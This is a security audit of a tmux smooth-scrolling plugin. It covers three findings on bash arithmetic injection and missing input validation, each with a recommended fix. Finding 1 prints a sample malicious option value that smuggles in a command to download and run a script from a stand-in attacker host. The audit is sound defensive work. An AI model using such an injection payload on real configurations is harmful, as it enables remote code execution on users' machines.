# Security Audit: tmux-smooth-scroll

**Date:** 2026-03-06
**Scope:** All source files in the repository

## Files Reviewed

| File | Purpose |
|---|---|
| `smooth-scroll.tmux` | Entry point |
| `src/init.sh` | Key rebinding initialization |
| `src/scroll.sh` | Scroll distance calculation, animator dispatch |
| `src/config.sh` | Reads tmux user options |
| `src/animate.sh` | Input validation + Perl dispatch |
| `src/animator.pl` | Easing math + tmux scroll execution |

## Findings

### Finding 1 (MEDIUM) — Arithmetic injection via tmux options

**Location:** `src/scroll.sh:32`, `src/config.sh:21`, `src/config.sh:27`

`config__speed()` returns the raw value of `@smooth-scroll-speed` from tmux options. In bash, arithmetic evaluation (`$((...))`) recursively expands variables. If a malicious `.tmux.conf` (e.g. sourced from an untrusted location) sets:

```
set -g @smooth-scroll-speed 'a[$(curl attacker.com/x|sh)]'
```

Bash arithmetic would evaluate the array subscript expression, executing the embedded command. The same class of issue applies to all numeric config values consumed in arithmetic contexts:

- `scroll.sh:32` — `BASE_DELAY=$((1000 + $(config__speed) * 90))`
- `config.sh:21` — `$((pane_height / 2))`
- `config.sh:27` — `$((pane_height))`

**Mitigating factor:** Exploiting this requires the ability to set tmux server options, which typically means the attacker already has shell access. However, it remains a risk if users copy-paste untrusted tmux configurations.

**Recommended fix:** Validate that all numeric config values match `^[0-9]+$` before using them in arithmetic contexts:

```bash
config__speed() {
    local speed="$(tmux show-option -gqv "@smooth-scroll-speed")"
    speed="${speed:-100}"
    [[ "$speed" =~ ^[0-9]+$ ]] || speed=100
    echo "$speed"
}
```

### Finding 2 (LOW) — No input validation on config values in scroll.sh

**Location:** `src/scroll.sh`

`scroll.sh` passes values from `config__*` functions directly into `animate.sh`. While `animate.sh:12-15` does validate its inputs with strict regex checks (`^[0-9]+$`, `^(up|down)$`, `^(linear|sine|quad)$`), the validation gap in `scroll.sh` means an invalid config value will silently cause the animation to `exit 1` with no user feedback.

**Recommended fix:** Add validation in `config.sh` (see Finding 1) so invalid values are caught at the source.

### Finding 3 (LOW) — Fallthrough case in scroll.sh

**Location:** `src/scroll.sh:27`

```bash
*)
    LINES="$SCROLL_TYPE"
    ;;
```

If `SCROLL_TYPE` is anything other than the known values, it's passed through raw. This is currently safe because `init.sh` only passes hardcoded strings, and `animate.sh` validates downstream. But it's a latent risk if the code is extended.

**Recommended fix:** Replace the fallthrough with an explicit exit:

```bash
*)
    exit 1
    ;;
```

## Positive Observations

- **`animate.sh:12-15`**: Strong input validation with strict regex allowlists before dispatching to Perl. This is the primary security boundary and it is well implemented.
- **`animator.pl:63`**: Uses the list form of `system("tmux", "send-keys", ...)` which bypasses the shell entirely, preventing shell injection.
- **No network access**: The plugin makes zero network calls.
- **No file writes**: The plugin only reads tmux state; it never writes to the filesystem.
- **No `eval`**: No use of `eval` or other dynamic code execution in shell scripts.
- **Minimal dependencies**: Only requires `bash`, `perl` (with `Time::HiRes`), and `tmux`.

## Summary

| Severity | Finding | Exploitable? |
|---|---|---|
| MEDIUM | Arithmetic injection via numeric tmux options | Only via malicious tmux config |
| LOW | No validation of config values before animate.sh boundary | Causes silent failure, not code execution |
| LOW | Fallthrough `LINES="$SCROLL_TYPE"` | Not reachable via current code paths |

**Overall assessment: Low risk.** The plugin has a small attack surface, no network access, no file writes, and good input validation at the Perl dispatch boundary. The arithmetic injection finding is the only noteworthy issue, and the fix is straightforward.
